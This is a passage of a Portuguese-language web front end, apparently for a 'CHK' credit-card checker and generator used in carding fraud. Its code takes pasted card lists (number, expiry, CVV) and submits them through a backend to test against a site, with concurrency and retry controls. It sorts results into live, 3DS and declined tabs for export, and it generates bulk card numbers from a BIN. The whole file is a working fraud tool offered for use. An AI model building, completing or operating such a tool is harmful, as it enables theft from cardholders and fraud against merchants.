font:700 .68rem system-ui;letter-spacing:1px;text-transform:uppercase;color:var(--mut)}
.slhead b{color:var(--acc);font:700 .95rem ui-monospace,monospace;
text-shadow:0 0 12px rgba(0,217,255,.55)}
input[type=range]{-webkit-appearance:none;width:100%;height:26px;background:transparent;margin-top:4px}
input[type=range]::-webkit-slider-runnable-track{height:6px;border-radius:99px;
background:linear-gradient(90deg,rgba(0,217,255,.65),rgba(0,100,255,.25))}
input[type=range]::-webkit-slider-thumb{-webkit-appearance:none;width:24px;height:24px;
border-radius:50%;background:#00d9ff;margin-top:-9px;border:2px solid #04121a;
box-shadow:0 0 16px rgba(0,217,255,.85)}
.metrics{display:grid;grid-template-columns:1fr 1fr;gap:7px}
.m{display:flex;justify-content:space-between;align-items:center;padding:10px;border-radius:9px;
background:rgba(0,0,0,.3);border:1px solid var(--line);font-size:.74rem}
.m b{font:600 15px ui-monospace,monospace}
.cvv b{color:var(--cvv)}.ccn b{color:var(--ccn)}.tds b{color:var(--tds)}.exi b{color:var(--exi)}
.dead b{color:var(--dead)}.done b{color:#fff}.err b{color:var(--err)}.spd b{color:var(--acc)}
.el{display:flex;justify-content:flex-end;align-items:center;gap:5px;margin-top:8px;
font:600 .58rem ui-monospace,monospace;letter-spacing:1px;color:var(--mut);opacity:.7}
.el i{font-style:normal;opacity:.6}
.el b{font:600 .68rem ui-monospace,monospace;color:var(--acc);opacity:.9}
.el.off b{color:var(--mut)}
.status{margin-top:6px;text-align:center;font:800 .72rem/1 system-ui;letter-spacing:1px;
padding:11px;border-radius:9px;text-transform:uppercase;overflow:hidden;
text-overflow:ellipsis;white-space:nowrap}
.hint{margin-top:6px;text-align:center;font:800 .6rem system-ui;letter-spacing:1px;
text-transform:uppercase;color:var(--mut)}
.wait{color:var(--warn);border:1px solid rgba(255,201,60,.2)}
.run{color:var(--acc);border:1px solid rgba(0,217,255,.28);animation:pulse 1.2s infinite}
.stp{color:var(--bad);border:1px solid rgba(255,61,110,.25)}
.bad{color:var(--bad);border:1px solid rgba(255,61,110,.28)}
@keyframes pulse{50%{opacity:.45}}
.prow{display:flex;align-items:center;gap:7px;margin-top:8px}
.prow .bar{flex:1;margin-top:0;height:4px;background:rgba(255,255,255,.06)}
.prow .bar i{background:linear-gradient(90deg,rgba(0,217,255,.75),rgba(0,100,255,.45))}
.prow b{font:700 .58rem ui-monospace,monospace;color:var(--mut);min-width:32px;text-align:right}
.tabs{display:flex;gap:5px;background:rgba(2,1,7,.5);padding:4px;border-radius:11px;
border:1px solid var(--line);overflow-x:auto}
.tab{flex:1;background:0;border:0;padding:11px 2px;border-radius:8px;color:var(--mut);
font:800 .68rem system-ui;letter-spacing:.4px;text-transform:uppercase;min-width:52px}
.tab i{font-style:normal;opacity:.6;font-size:.9em;margin-left:2px}
.tab.on{background:#191336;color:var(--acc)}
.logs{height:290px;overflow-y:auto;overscroll-behavior:contain;background:rgba(2,1,7,.7);
border:1px solid var(--line);border-radius:10px;padding:9px;
font:12.5px/1.5 ui-monospace,monospace;white-space:pre-wrap;overflow-wrap:anywhere;word-break:break-word}
.ln{display:block;padding:5px 8px;border-radius:5px;margin-bottom:3px;border-left:3px solid}
.l-cvv{background:rgba(0,255,133,.08);color:var(--cvv);border-color:var(--cvv)}
.l-ccn{background:rgba(0,229,255,.08);color:var(--ccn);border-color:var(--ccn)}
.l-3ds{background:rgba(196,107,255,.08);color:var(--tds);border-color:var(--tds)}
.l-exist{background:rgba(255,159,67,.08);color:var(--exi);border-color:var(--exi)}
.l-dead{background:rgba(255,61,110,.05);color:var(--dead);border-color:rgba(255,61,110,.3)}
.l-err{background:rgba(255,201,60,.07);color:var(--err);border-color:var(--err)}
.l-raw{background:rgba(140,150,200,.06);color:#c3cbe8;border-color:rgba(140,150,200,.35)}
.lg{display:block;padding:5px 7px;border-radius:5px;margin-bottom:3px;
border-left:3px solid rgba(0,255,133,.35);background:rgba(0,255,133,.06);color:#8ffcc8}
.head{display:flex;justify-content:space-between;align-items:center;gap:8px;margin-bottom:6px;
font:700 .68rem system-ui;letter-spacing:1px;text-transform:uppercase;color:var(--mut)}
.head span{overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.hbtns{display:flex;gap:5px;flex:0 0 auto;flex-wrap:wrap;justify-content:flex-end}
.hbtns button{width:auto;flex:0 0 auto;min-width:0;padding:8px 10px;font-size:.6rem;
background:rgba(0,217,255,.1);color:var(--acc);border:1px solid rgba(0,217,255,.25)}
.hbtns button.dg{background:rgba(255,61,110,.1);color:var(--dead);border-color:rgba(255,61,110,.3)}
.hbtns button.all{background:linear-gradient(135deg,#ff2d55,#c4002f);color:#fff;
border:1px solid rgba(255,90,120,.75);font-weight:900;letter-spacing:1px}
.bar{height:8px;border-radius:99px;background:rgba(255,255,255,.07);overflow:hidden;margin-top:10px}
.bar i{display:block;height:100%;width:0;background:linear-gradient(90deg,#00d9ff,#0064ff);
transition:width .18s}
.gm{display:grid;grid-template-columns:repeat(4,minmax(0,1fr));gap:6px}
.gm .m{display:flex;flex-direction:column;align-items:center;gap:2px;padding:9px 3px;
font:700 .53rem system-ui;letter-spacing:.5px;text-transform:uppercase;color:var(--mut)}
.gm .m b{font:700 13px ui-monospace,monospace;color:#fff;white-space:nowrap;
overflow:hidden;text-overflow:ellipsis;max-width:100%}
@media(max-width:900px){
  .grid{grid-template-columns:1fr}
  body:before{display:none}
  .card{backdrop-filter:none;background:rgba(18,14,34,.93)}
}
</style></head><body>
<div class="wrap">
<div class="top">
  <h1>AZURE <span>CHK</span></h1>
  <button type="button" id="nav">Gerador</button>
</div>

<div id="pane-chk">
<div class="grid">
  <div class="card">
    <textarea id="in" wrap="off" placeholder="Cole a lista — 0000000000000000|00|0000|000
Aceita | espaço , : e também lista colada em bloco.
Ela se reorganiza sozinha: um cartão por linha."></textarea>
    <div class="hint" id="cnt">0 válidas</div>
    <div class="row">
      <button type="button" id="go">Iniciar</button>
      <button type="button" id="stop" disabled>Parar</button>
      <button type="button" id="paste">Colar</button>
      <button type="button" id="org">Organizar</button>
      <button type="button" id="clr">Limpar</button>
    </div>
    <div class="slide">
      <div class="slhead"><span>Conexões (site = 10)</span><b id="pwv">10</b></div>
      <input type="range" id="pw" min="1" max="25" step="1" value="10">
    </div>
    <div class="slide">
      <div class="slhead"><span>Reenvios em erro (site reenfileira)</span><b id="rtv">3</b></div>
      <input type="range" id="rt" min="0" max="8" step="1" value="3">
    </div>
  </div>
  <div class="card">
    <div class="metrics">
      <div class="m cvv"><span>CVV</span><b id="s-cvv">0</b></div>
      <div class="m ccn"><span>CCN</span><b id="s-ccn">0</b></div>
      <div class="m tds"><span>3DS</span><b id="s-3ds">0</b></div>
      <div class="m exi"><span>EXIST</span><b id="s-exist">0</b></div>
      <div class="m dead"><span>DECL</span><b id="s-dead">0</b></div>
      <div class="m done"><span>Feitos</span><b id="s-done">0</b></div>
      <div class="m err"><span>Erros</span><b id="s-err">0</b></div>
      <div class="m spd"><span>Conex.</span><b id="s-conn">0</b></div>
      <div class="m spd"><span>Req/s</span><b id="s-rate">0</b></div>
      <div class="m spd"><span>TLS</span><b id="s-tls">-</b></div>
      <div class="m spd"><span>Sonda</span><b id="s-probe">-</b></div>
    </div>
    <div class="el off" id="el"><i>duração</i><b id="elv">00:00</b></div>
    <div class="status wait" id="st">Aguardando</div>
    <div class="prow"><div class="bar"><i id="pg"></i></div><b id="pgt">0%</b></div>
  </div>
</div>
<div class="tabs">
  <button class="tab on" data-t="cvv">CVV <i id="c-cvv">0</i></button>
  <button class="tab" data-t="ccn">CCN <i id="c-ccn">0</i></button>
  <button class="tab" data-t="3ds">3DS <i id="c-3ds">0</i></button>
  <button class="tab" data-t="exist">Exist <i id="c-exist">0</i></button>
  <button class="tab" data-t="dead">Decl <i id="c-dead">0</i></button>
  <button class="tab" data-t="err">Erro <i id="c-err">0</i></button>
  <button class="tab" data-t="raw">RAW <i id="c-raw">0</i></button>
</div>
<div class="card">
  <div class="head"><span id="lt">CVV logs</span>
    <span class="hbtns">
      <button type="button" id="exp">Exportar</button>
      <button type="button" id="clrlog">Limpar aba</button>
      <button type="button" id="wipe" class="dg">Mortos</button>
      <button type="button" id="wipeall" class="all">Limpar</button>
    </span></div>
  <div class="logs" id="logs"></div>
</div>
</div>

<div id="pane-gen">
<div class="card">
  <div class="field" style="margin-top:10px">
    <label class="lbl" for="bin">BIN (x = dígito aleatório, máx 16)</label>
    <div class="fw">
      <input class="f" id="bin" placeholder="406669xxxxxxxxxx" inputmode="text"
        autocomplete="off" autocorrect="off" autocapitalize="none" spellcheck="false"
        enterkeyhint="done" maxlength="16">
      <button type="button" class="xbtn" id="bin-clr">×</button>
    </div>
  </div>
  <div class="row">
    <button type="button" id="bin-paste">Colar BIN</button>
  </div>
  <div class="field">
    <label class="lbl" for="qty">Quantidade</label>
    <div class="selwrap">
      <select class="f" id="qty"></select>
      <span class="chev">▼</span>
    </div>
  </div>
  <div class="field">
    <label class="lbl" for="cvv">CVV</label>
    <input class="f" id="cvv" value="random" autocomplete="off" autocapitalize="none"
      spellcheck="false" enterkeyhint="done" maxlength="4">
  </div>
  <div class="field">
    <label class="lbl" for="mes-in">Mês de expiração</label>
    <div class="selwrap">
      <select class="f" id="mes-in"></select>
      <span class="chev">▼</span>
    </div>
  </div>
  <div class="field">
    <label class="lbl" for="ano-in">Ano de expiração</label>
    <div class="selwrap">
      <select class="f" id="ano-in"></select>
      <span class="chev">▼</span>
    </div>
  </div>
  <div style="margin-top:16px">
    <label class="lbl">Formato do ano</label>
    <div class="seg">
      <button type="button" class="on" data-v="2">2 dig (30)</button>
      <button type="button" data-v="4">4 dig (2030)</button>
    </div>
  </div>
  <div class="row">
    <button type="button" id="g-go">Gerar</button>
    <button type="button" id="g-stop" disabled>Parar</button>
  </div>
  <div class="row3">
    <button type="button" id="g-copy">Copiar</button>
    <button type="button" id="g-exp">Exportar</button>
    <button type="button" id="g-clr">Limpar</button>
  </div>
  <div class="bar"><i id="g-pg"></i></div>
  <div class="status wait" id="g-st">Aguardando</div>
</div>
<div class="card">
  <div class="gm">
    <div class="m"><span>Gerados</span><b id="g-done">0</b></div>
    <div class="m"><span>Total</span><b id="g-total">0</b></div>
    <div class="m"><span>Formato</span><b id="g-fmt">2d</b></div>
    <div class="m"><span>CVV</span><b id="g-cvv">-</b></div>
  </div>
</div>
<div class="card">
  <div class="lhead head"><span id="g-lt">Saida</span>
    <span class="hbtns"><button type="button" id="g-cp2">Copiar tudo</button></span></div>
  <div class="logs" id="g-logs"></div>
</div>
</div>
</div>

<script>
const $=i=>document.getElementById(i);
const KEYS=["cvv","ccn","3ds","exist","dead","err"];
const S={cvv:0,ccn:0,"3ds":0,exist:0,dead:0,err:0,done:0,total:0};
const NM={cvv:"CVV",ccn:"CCN","3ds":"3DS",exist:"Existentes",dead:"Declinados",err:"Erros",raw:"RAW"};
const LOGS={cvv:[],ccn:[],"3ds":[],exist:[],dead:[],err:[]};
const AUDIT=[];
const GEN_LINES=[];
const GSEEN=new Set();
const KEEP=20000,DOM=300;
let tab="cvv",es=null,pwT=null,back=1000,wl=null,esT=null,rtT=null,cntT=null;
let yf="2",busyInput=false;
let t0=0,elT=null,elFreeze="";

const p2=n=>String(n).padStart(2,"0");
function elFmt(ms){
 const s=Math.max(0,Math.floor(ms/1000));
 const h=Math.floor(s/3600),m=Math.floor(s%3600/60),ss=s%60;
 return h?p2(h)+":"+p2(m)+":"+p2(ss):p2(m)+":"+p2(ss);
}
function elDraw(){
 if(elFreeze){$("elv").textContent=elFreeze;$("el").className="el";return;}
 $("elv").textContent=t0?elFmt(Date.now()-t0):"00:00";
 $("el").className=t0?"el":"el off";
}
function elStart(){
 elFreeze="";clearInterval(elT);t0=Date.now();elDraw();
 elT=setInterval(elDraw,250);
}
function elStop(){
 clearInterval(elT);elT=null;elFreeze="";t0=0;elDraw();
}
function elFreezeNow(){
 if(!t0&&!elT)return;
 clearInterval(elT);elT=null;
 if(t0)elFreeze=elFmt(Date.now()-t0);
 t0=0;elDraw();
}
function elHold(sec){
 clearInterval(elT);elT=null;t0=0;
 elFreeze=elFmt((sec||0)*1000);elDraw();
}

async function wake(){try{if("wakeLock" in navigator)wl=await navigator.wakeLock.request("screen");}catch(e){}}
document.addEventListener("visibilitychange",()=>{
 if(document.visibilityState==="visible"){wake();back=1000;connect();}});

$("nav").onclick=()=>{
 const g=document.body.classList.toggle("gen");
 $("nav").textContent=g?"Voltar ao CHK":"Gerador";
 if(!g){draw();renderLog(true);}
};

function chkStatus(c,t){$("st").className="status "+c;$("st").textContent=t;}
function draw(){$("s-cvv").textContent=S.cvv;$("s-ccn").textContent=S.ccn;
 $("s-3ds").textContent=S["3ds"];$("s-exist").textContent=S.exist;
 $("s-dead").textContent=S.dead;$("s-err").textContent=S.err;
 $("s-done").textContent=S.total?S.done+"/"+S.total:S.done;
 const pc=S.total?Math.min(100,S.done/S.total*100):0;
 $("pg").style.width=pc.toFixed(1)+"%";
 $("pgt").textContent=Math.round(pc)+"%";}
function counts(){KEYS.forEach(k=>{const e=$("c-"+k);if(e)e.textContent=(LOGS[k]||[]).length;});
 const r=$("c-raw");if(r)r.textContent=AUDIT.length;}

let logQ=[],logRaf=0;
function flushLogs(){
 logRaf=0;
 const box=$("logs");
 if(!box||!logQ.length) return;
 const near=box.scrollHeight-box.scrollTop-box.clientHeight<70;
 const f=document.createDocumentFragment();
 logQ.forEach(l=>{const s=document.createElement("span");
  s.className="ln l-"+l[0];s.textContent=l[1];f.appendChild(s);});
 logQ=[];
 box.appendChild(f);
 while(box.children.length>DOM)box.removeChild(box.firstChild);
 if(near)box.scrollTop=box.scrollHeight;
}
function renderRaw(force){
 const box=$("logs");
 const near=box.scrollHeight-box.scrollTop-box.clientHeight<70;
 box.innerHTML="";
 const f=document.createDocumentFragment();
 AUDIT.slice(-DOM).forEach(r=>{
  const s=document.createElement("span");
  s.className="ln l-raw";
  s.textContent="#"+r.i+" · "+r.cc+" · HTTP "+r.http+" · "+r.ct+" · "+r.ms+"ms · "+r.att+"x\n"+r.body;
  f.appendChild(s);
 });
 box.appendChild(f);
 if(force||near)box.scrollTop=box.scrollHeight;
 $("lt").textContent="RAW — corpo + auditoria";
}
function renderLog(force){
 if(tab==="raw"){renderRaw(force);return;}
 const box=$("logs"),arr=LOGS[tab]||[];
 const near=box.scrollHeight-box.scrollTop-box.clientHeight<70;
 box.innerHTML="";
 const f=document.createDocumentFragment();
 arr.slice(-DOM).forEach(l=>{const s=document.createElement("span");
  s.className="ln l-"+tab;s.textContent=l;f.appendChild(s);});
 box.appendChild(f);
 if(force||near)box.scrollTop=box.scrollHeight;
 $("lt").textContent=NM[tab]+" logs";
}
function addLog(t,l){
 const arr=LOGS[t]||(LOGS[t]=[]);
 arr.push(l);
 if(arr.length>KEEP)arr.shift();
 counts();
 if(t!==tab)return;
 logQ.push([t,l]);
 if(!logRaf)logRaf=requestAnimationFrame(flushLogs);
}
document.querySelectorAll(".tab").forEach(b=>b.onclick=()=>{
 document.querySelectorAll(".tab").forEach(x=>x.classList.remove("on"));
 b.classList.add("on");tab=b.dataset.t;renderLog(true);});

function clearTag(t){
 if(t==="raw"){AUDIT.length=0;counts();if(tab==="raw")renderRaw(true);return;}
 if(!(t in LOGS))return;
 LOGS[t]=[];S[t]=0;counts();draw();
 if(t===tab)renderLog(true);
}

function chkReset(){
 KEYS.forEach(k=>LOGS[k]=[]);AUDIT.length=0;counts();renderLog(true);
 Object.keys(S).forEach(k=>S[k]=0);draw();
 logQ=[];elStop();
 $("s-rate").textContent="0";$("s-conn").textContent="0";
 $("go").disabled=false;$("stop").disabled=true;chkStatus("wait","Aguardando");
}

async function resync(){
 try{
  const r=await fetch("/api/chk/state",{cache:"no-store"});
  const d=await r.json();
  KEYS.forEach(k=>LOGS[k]=(d.results[k]||[]).slice(-KEEP));
  AUDIT.length=0;
  (d.audit||[]).forEach(x=>AUDIT.push(x));
  Object.assign(S,d.stats);S.done=d.done;S.total=d.total;draw();counts();renderLog(true);
  $("s-conn").textContent=d.alive;$("s-rate").textContent=d.rate;
  if(d.tls)$("s-tls").textContent=d.tls;
  if(d.running){
   chkStatus("run","Testando");$("go").disabled=true;$("stop").disabled=false;
   elFreeze="";t0=Date.now()-(d.el||0)*1000;clearInterval(elT);elT=setInterval(elDraw,250);elDraw();
  }
  else if(d.done>0){elHold(d.el);chkStatus("stp","Finalizado");$("go").disabled=false;$("stop").disabled=true;}
  else{elStop();chkStatus("wait","Aguardando");$("go").disabled=false;$("stop").disabled=true;}
 }catch(e){}
}
function chkEvent(d){
 if(d.type==="wipe"){chkReset();return;}
 if(d.type==="clear"){clearTag(d.tag);return;}
 if(d.type==="started"){elStart();return;}
 if(d.type==="result"){Object.assign(S,d.stats);S.done=d.done;S.total=d.total;
  $("s-conn").textContent=d.alive;
  if(d.rec){AUDIT.push(d.rec);if(AUDIT.length>KEEP)AUDIT.shift();counts();
   if(tab==="raw"){const box=$("logs");
    const near=box.scrollHeight-box.scrollTop-box.clientHeight<70;
    const s=document.createElement("span");s.className="ln l-raw";
    s.textContent="#"+d.rec.i+" · "+d.rec.cc+" · HTTP "+d.rec.http+" · "+d.rec.ct+" · "+d.rec.ms+"ms · "+d.rec.att+"x\n"+d.rec.body;
    box.appendChild(s);while(box.children.length>DOM)box.removeChild(box.firstChild);
    if(near)box.scrollTop=box.scrollHeight;}}
  draw();addLog(d.tag,d.line);}
 else if(d.type==="tick"){$("s-rate").textContent=d.rate;$("s-conn").textContent=d.alive;
  if(d.total){S.done=d.done;S.total=d.total;}
  if($("stop").disabled===false)chkStatus("run","Testando");
  draw();}
 else if(d.type==="done"){Object.assign(S,d.stats);S.done=d.done;draw();
  if(d.rate!=null)$("s-rate").textContent=d.rate;elFreezeNow();
  chkStatus(d.total?"stp":"wait",d.total?"Finalizado":"Aguardando");
  $("go").disabled=false;$("stop").disabled=true;}
}

function setCount(n){
 $("cnt").textContent=n+" válida"+(n===1?"":"s");
 $("cnt").style.color=n?"var(--acc)":"var(--bad)";
}
async function fmtText(txt){
 try{
  const r=await fetch("/api/chk/format",{method:"POST",
   headers:{"Content-Type":"application/json"},body:JSON.stringify({raw:txt})});
  const j=await r.json();
  return {n:j.n|0, txt:j.txt||""};
 }catch(e){return {n:0,txt:""};}
}
function refreshCount(){
 clearTimeout(cntT);
 cntT=setTimeout(async()=>{
  const raw=$("in").value;
  if(!raw.trim()){setCount(0);$("cnt").style.color="var(--mut)";return;}
  const r=await fmtText(raw);
  setCount(r.n);
 },220);
}
$("in").addEventListener("input",refreshCount);

$("in").addEventListener("paste",async e=>{
 const dt=e.clipboardData||window.clipboardData;
 if(!dt) return;
 e.preventDefault();
 const el=$("in");
 const bruto=dt.getData("text");
 const r=await fmtText(bruto);
 const a=el.selectionStart==null?el.value.length:el.selectionStart;
 const b=el.selectionEnd==null?a:el.selectionEnd;
 const antes=el.value.slice(0,a), depois=el.value.slice(b);
 const sepA=(antes && !antes.endsWith("\n"))?"\n":"";
 const sepB=(depois && !depois.startsWith("\n"))?"\n":"";
 el.value=antes+sepA+r.txt+sepB+depois;
 const pos=(antes+sepA+r.txt).length;
 try{el.setSelectionRange(pos,pos);}catch(x){}
 refreshCount();
});

$("in").addEventListener("blur",async()=>{
 busyInput=false;
 const v=$("in").value;
 if(!v.trim())return;
 const r=await fmtText(v);
 if(r.txt && r.txt!==v) $("in").value=r.txt;
 refreshCount();
});
$("in").addEventListener("focus",()=>{busyInput=true;});

$("org").onclick=async()=>{
 const v=$("in").value;
 if(!v.trim())return;
 const r=await fmtText(v);
 if(r.txt) $("in").value=r.txt;
 setCount(r.n);
};

$("paste").onclick=async()=>{
 let bruto="";
 try{
  if(navigator.clipboard&&navigator.clipboard.readText) bruto=await navigator.clipboard.readText();
 }catch(e){bruto="";}
 if(!bruto||!/\d{13,16}/.test(bruto)) bruto=genCopyText();
 if(!bruto.trim())return;
 const el=$("in");
 const r=await fmtText(bruto);
 if(!r.txt)return;
 const tem=new Set(el.value.match(/\d{13,16}/g)||[]);
 const vistos=new Set();
 const add=r.txt.split("\n").filter(l=>{
  const p=(l.match(/\d{13,16}/)||[])[0];
  if(!p||tem.has(p)||vistos.has(p))return false;
  vistos.add(p);return true;
 });
 if(!add.length){refreshCount();return;}
 const cur=el.value.replace(/\s+$/,"");
 el.value=(cur?cur+"\n":"")+add.join("\n");
 refreshCount();
 el.scrollTop=el.scrollHeight;
};

function genStatus(c,t){$("g-st").className="status "+c;$("g-st").textContent=t;}
function genPintar(done,total){
 $("g-done").textContent=done;$("g-total").textContent=total;
 $("g-pg").style.width=total?Math.min(100,done/total*100)+"%":"0";}
function genAdd(arr,force){
 const box=$("g-logs");
 const near=box.scrollHeight-box.scrollTop-box.clientHeight<80;
 const f=document.createDocumentFragment();
 let n=0;
 arr.forEach(l=>{
  if(GSEEN.has(l))return;
  GSEEN.add(l);GEN_LINES.push(l);n++;
  const s=document.createElement("span");s.className="lg";s.textContent=l;f.appendChild(s);
 });
 if(!n)return;
 if(GEN_LINES.length>KEEP)GEN_LINES.splice(0,GEN_LINES.length-KEEP);
 box.appendChild(f);
 while(box.children.length>KEEP)box.removeChild(box.firstChild);
 if(force||near)box.scrollTop=box.scrollHeight;
}
function genCopyText(){
 const s=new Set(),out=[];
 for(const l of GEN_LINES){if(s.has(l))continue;s.add(l);out.push(l);}
 return out.join("\n");
}
async function copyText(t){
 if(!t)return false;
 try{
  if(navigator.clipboard&&navigator.clipboard.writeText){
   await navigator.clipboard.writeText(t);return true;
  }
 }catch(e){}
 try{
  const ta=document.createElement("textarea");
  ta.value=t;ta.style.position="fixed";ta.style.top="-1000px";
  document.body.appendChild(ta);ta.select();
  const ok=document.execCommand("copy");ta.remove();return ok;
 }catch(e){return false;}
}
function genResync(){
 return fetch("/api/gen/state",{cache:"no-store"}).then(r=>r.json())
 .then(d=>{
  GEN_LINES.length=0;GSEEN.clear();
  $("g-logs").innerHTML="";genAdd(d.lines||[],true);
  genPintar(d.done,d.total);
  if(d.meta){$("g-fmt").textContent=(d.meta.formato||2)+"d";
   $("g-cvv").textContent=d.meta.cvv||"-";}
  if(d.running){genStatus("run","Gerando");$("g-go").disabled=true;$("g-stop").disabled=false;}
  else if(d.done>0){genStatus("stp","Concluido");$("g-go").disabled=false;$("g-stop").disabled=true;}
 }).catch(()=>{});
}
function genEvent(d){
 if(d.type==="batch"){genAdd(d.lines||[]);genPintar(d.done,d.total);}
 else if(d.type==="done"){
  genPintar(d.done,d.total);
  $("g-go").disabled=false;$("g-stop").disabled=true;
  if(d.err){genStatus("bad",d.err);return;}
  if(!d.done){genStatus("bad","Nada gerado");return;}
  genStatus("stp","Concluido");
 }
}
document.querySelectorAll(".seg button").forEach(b=>b.onclick=()=>{
 document.querySelectorAll(".seg button").forEach(x=>x.classList.remove("on"));
 b.classList.add("on");yf=b.dataset.v;$("g-fmt").textContent=yf+"d";});

const MESES=["Janeiro","Fevereiro","Março","Abril","Maio","Junho","Julho",
"Agosto","Setembro","Outubro","Novembro","Dezembro"];
const QTDS=[300,600,800,1000,1500,2000,3000,5000];
const ANO0=new Date().getFullYear();

function fillSel(sel,opts){
 const f=document.createDocumentFragment();
 opts.forEach(o=>{
  const op=document.createElement("option");
  op.value=o[0];op.textContent=o[1];f.appendChild(op);
 });
 sel.innerHTML="";sel.appendChild(f);
}

fillSel($("qty"),QTDS.map(n=>[String(n),String(n)]));
fillSel($("mes-in"),[["","Aleatório"]].concat(
 MESES.map((n,i)=>[p2(i+1),p2(i+1)+" — "+n])));
fillSel($("ano-in"),[["","Aleatório"]].concat(
 Array.from({length:11},(_,i)=>[String(ANO0+i),String(ANO0+i)])));

const selMeses=()=>{const v=$("mes-in").value;return v?[+v]:[];};
const selAnos=()=>{
 const v=$("ano-in").value;
 if(v) return [+v];
 return Array.from({length:11},(_,i)=>ANO0+i);
};

const cleanBin=v=>String(v||"").replace(/[^0-9xX]/g,"").slice(0,16);

function setBin(txt){
 const el=$("bin");
 const c=cleanBin(txt);
 el.value=c;
 try{el.setSelectionRange(c.length,c.length);}catch(e){}
}

$("bin").addEventListener("paste",e=>{
 const dt=e.clipboardData||window.clipboardData;
 if(!dt) return;
 e.preventDefault();
 const el=$("bin");
 const txt=cleanBin(dt.getData("text"));
 const a=el.selectionStart==null?el.value.length:el.selectionStart;
 const b=el.selectionEnd==null?el.value.length:el.selectionEnd;
 const novo=(el.value.slice(0,a)+txt+el.value.slice(b)).slice(0,16);
 el.value=novo;
 try{el.setSelectionRange(novo.length,novo.length);}catch(x){}
});

$("bin").addEventListener("input",()=>{
 const el=$("bin"),v=el.value,c=cleanBin(v);
 if(c===v) return;
 const pos=el.selectionStart==null?v.length:el.selectionStart;
 el.value=c;
 const np=Math.max(0,pos-(v.length-c.length));
 try{el.setSelectionRange(np,np);}catch(e){}
});

$("bin").addEventListener("focus",()=>{busyInput=true;});
$("bin").addEventListener("blur",()=>{busyInput=false;});

$("bin-clr").onclick=()=>{
 $("bin").value="";
 try{$("bin").focus({preventScroll:true});}catch(e){$("bin").focus();}
};

$("bin-paste").onclick=async()=>{
 let txt="";
 try{
  if(navigator.clipboard&&navigator.clipboard.readText){
   txt=await navigator.clipboard.readText();
  }
 }catch(e){txt="";}
 if(!txt){
  genStatus("bad","Libere a área de transferência e toque de novo");
  try{$("bin").focus({preventScroll:true});}catch(e){}
  return;
 }
 const c=cleanBin(txt);
 if(!c){genStatus("bad","Nada de BIN na área de transferência");return;}
 setBin(c);
 genStatus("wait","BIN colada");
 try{$("bin").blur();}catch(e){}
};

$("cvv").addEventListener("focus",()=>{busyInput=true;});
$("cvv").addEventListener("blur",()=>{busyInput=false;});
$("cvv").addEventListener("change",()=>{
 const el=$("cvv"),c=el.value.trim().toLowerCase();
 if(c!==el.value) el.value=c;
});

function connect(){
 clearTimeout(esT);
 if(es){try{es.close();}catch(e){}es=null;}
 es=new EventSource("/api/stream");
 es.onopen=()=>{back=1000;resync();genResync();};
 es.onmessage=e=>{let d;try{d=JSON.parse(e.data);}catch(x){return;}
  if(d.ns==="gen")genEvent(d);else chkEvent(d);};
 es.onerror=()=>{
  if(es){try{es.close();}catch(e){}es=null;}
  clearTimeout(esT);
  esT=setTimeout(connect,back);
  back=Math.min(15000,Math.round(back*1.7));
 };
}

$("pw").oninput=e=>{const v=e.target.value;$("pwv").textContent=v;
 clearTimeout(pwT);pwT=setTimeout(()=>fetch("/api/chk/power",{method:"POST",
 headers:{"Content-Type":"application/json"},body:JSON.stringify({v:+v})}),180);};
$("rt").oninput=e=>{const v=e.target.value;$("rtv").textContent=v;
 clearTimeout(rtT);rtT=setTimeout(()=>fetch("/api/chk/retries",{method:"POST",
 headers:{"Content-Type":"application/json"},body:JSON.stringify({v:+v})}),180);};
$("go").onclick=async()=>{
 let raw=$("in").value.trim();
 if(!raw)return chkStatus("wait","Lista vazia");
 const fmt=await fmtText(raw);
 if(fmt.txt){$("in").value=fmt.txt;raw=fmt.txt;}
 if(!fmt.n){return chkStatus("wait","Nenhuma linha valida");}
 $("go").disabled=true;$("stop").disabled=false;
 $("s-probe").textContent="...";
 chkStatus("run","Sondando site");
 const r=await fetch("/api/chk/start",{method:"POST",headers:{"Content-Type":"application/json"},
  body:JSON.stringify({raw,power:+$("pw").value,retries:+$("rt").value})});
 const j=await r.json();
 if(!j.ok){
  elStop();$("s-probe").textContent="falhou";
  chkStatus("bad",j.msg||"Erro");$("go").disabled=false;$("stop").disabled=true;return;
 }
 $("s-probe").textContent="ok";
 if(j.tls)$("s-tls").textContent=j.tls;
 logQ=[];AUDIT.length=0;counts();
 $("s-conn").textContent=$("pw").value;$("s-rate").textContent="0";
 S.done=0;S.total=j.n;draw();resync();};
$("stop").onclick=async()=>{elFreezeNow();await fetch("/api/chk/stop",{method:"POST"});};
$("clr").onclick=()=>{$("in").value="";setCount(0);$("cnt").style.color="var(--mut)";$("in").focus();};
$("exp").onclick=()=>{const a=document.createElement("a");a.href="/api/chk/export?tag="+tab;
 a.download="chk_"+tab+".txt";a.click();};
$("clrlog").onclick=async()=>{
 const t=tab;clearTag(t);
 await fetch("/api/chk/clear_tag",{method:"POST",headers:{"Content-Type":"application/json"},
  body:JSON.stringify({tag:t})}).catch(()=>{});};

$("wipeall").onclick=()=>{
 chkReset();
 fetch("/api/chk/wipe",{method:"POST",cache:"no-store"})
  .then(r=>r.json())
  .then(()=>{chkReset();resync();})
  .catch(()=>{});
};

$("wipe").onclick=()=>{
 clearTag("dead");clearTag("err");
 fetch("/api/chk/clear",{method:"POST",cache:"no-store"}).catch(()=>{});
};

$("g-go").onclick=()=>{
 const bin=cleanBin($("bin").value);
 if(bin!==$("bin").value) $("bin").value=bin;
 if(!bin){genStatus("bad","Informe o BIN");$("bin").focus();return;}
 GEN_LINES.length=0;GSEEN.clear();
 $("g-logs").innerHTML="";genPintar(0,0);
 $("g-cvv").textContent=$("cvv").value.trim()||"-";
 genStatus("run","Gerando");$("g-go").disabled=true;$("g-stop").disabled=false;
 fetch("/api/gen/start",{method:"POST",headers:{"Content-Type":"application/json"},
  body:JSON.stringify({bin:bin,qty:$("qty").value,
   months:selMeses(),years:selAnos(),
   year_fmt:+yf,cvv:$("cvv").value})})
 .then(r=>r.json())
 .then(j=>{
  if(!j.ok){genStatus("bad",j.msg||"Erro");$("g-go").disabled=false;$("g-stop").disabled=true;return;}
  $("g-total").textContent=j.n;
 })
 .catch(()=>{genStatus("bad","Falha local");$("g-go").disabled=false;$("g-stop").disabled=true;});
};
$("g-stop").onclick=()=>{fetch("/api/gen/stop",{method:"POST"}).catch(()=>{});};
$("g-clr").onclick=()=>{fetch("/api/gen/wipe",{method:"POST"}).catch(()=>{});
